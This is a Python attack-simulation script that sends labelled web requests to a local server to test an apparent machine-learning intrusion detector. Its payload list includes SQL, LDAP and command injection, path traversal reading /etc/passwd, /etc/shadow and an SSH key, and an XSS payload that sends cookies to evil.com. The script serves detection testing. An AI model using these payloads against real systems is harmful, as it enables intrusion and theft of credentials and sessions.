import requests
import time
from colorama import Fore, Style, init

init(autoreset=True)

BASE_URL = "http://127.0.0.1:5000"

# Attack Payloads (Mixed with Safe, Suspicious, and CRITICAL)
attacks = [
    # --- LEVEL 1: SAFE (Green) ---
    {
        "name": "Safe: Homepage Visit",
        "url": f"{BASE_URL}/",
        "type": "Safe Traffic"
    },
    {
        "name": "Safe: Login Page",
        "url": f"{BASE_URL}/login",
        "type": "Safe Traffic"
    },

    # --- LEVEL 2: SUSPICIOUS (Yellow) ---
    {
        "name": "Suspicious: SQL Injection Probe",
        "url": f"{BASE_URL}/login?username=admin' OR 1=1--",
        "type": "SQL Injection Probe"
    },
    {
        "name": "Suspicious: XSS Script Tag",
        "url": f"{BASE_URL}/search?q=<script>alert('XSS')</script>",
        "type": "Cross-Site Scripting"
    },
    {
        "name": "Suspicious: Path Traversal",
        "url": f"{BASE_URL}/search?file=../../etc/passwd",
        "type": "Directory Traversal"
    },

    # --- LEVEL 3: CRITICAL (Red) ---
    {
        "name": "Critical: Advanced SQL Injection",
        "url": f"{BASE_URL}/login?username=admin&password=' UNION SELECT * FROM users--",
        "type": "SQL Injection Attack"
    },
    {
        "name": "Critical: Command Injection",
        "url": f"{BASE_URL}/search?cmd=; ls -la; cat /etc/passwd",
        "type": "Command Injection"
    },
    {
        "name": "Critical: XSS with Cookie Theft",
        "url": f"{BASE_URL}/search?q=<script>document.location='http://evil.com?cookie='+document.cookie</script>",
        "type": "Stored XSS Attack"
    },
    {
        "name": "Critical: LDAP Injection",
        "url": f"{BASE_URL}/login?username=*)(uid=*))(|(uid=*",
        "type": "LDAP Injection"
    },
    {
        "name": "Critical: Multiple Attack Vectors",
        "url": f"{BASE_URL}/admin?user=admin' OR '1'='1&cmd=cat /etc/shadow&file=../../../root/.ssh/id_rsa",
        "type": "Combined Attack"
    }
]

def simulate_attack(attack):
    """Send attack request to the server"""
    try:
        response = requests.get(attack["url"], timeout=5)
        return response.status_code
    except Exception as e:
        return f"Error: {e}"

def attacker_sim():
    print(Fore.CYAN + "="*70)
    print(Fore.CYAN + "NETWORK TRAFFIC ATTACK SIMULATOR")
    print(Fore.CYAN + "Testing Random Forest ML Model")
    print(Fore.CYAN + "="*70 + "\n")

    for i, attack in enumerate(attacks, 1):
        print(f"\n[{i}/{len(attacks)}] {Fore.YELLOW}{attack['name']}")
        print(f"    Type: {attack['type']}")
        print(f"    URL: {attack['url'][:80]}...")

        # Send request
        status = simulate_attack(attack)

        if "Safe" in attack['name']:
            print(f"    {Fore.GREEN}✓ Status: {status} (Expected: Normal)")
        elif "Suspicious" in attack['name']:
            print(f"    {Fore.YELLOW}⚠ Status: {status} (Expected: Suspicious)")
        else:
            print(f"    {Fore.RED}✗ Status: {status} (Expected: Attack)")

        time.sleep(1)  # Delay between requests

    print(f"\n{Fore.CYAN}{'='*70}")
    print(Fore.GREEN + " Attack simulation completed!")
    print(Fore.CYAN + " Check dashboard: http://127.0.0.1:5000/admin-dashboard")
    print(Fore.CYAN + "="*70)

if __name__ == "__main__": 
    attacker_sim()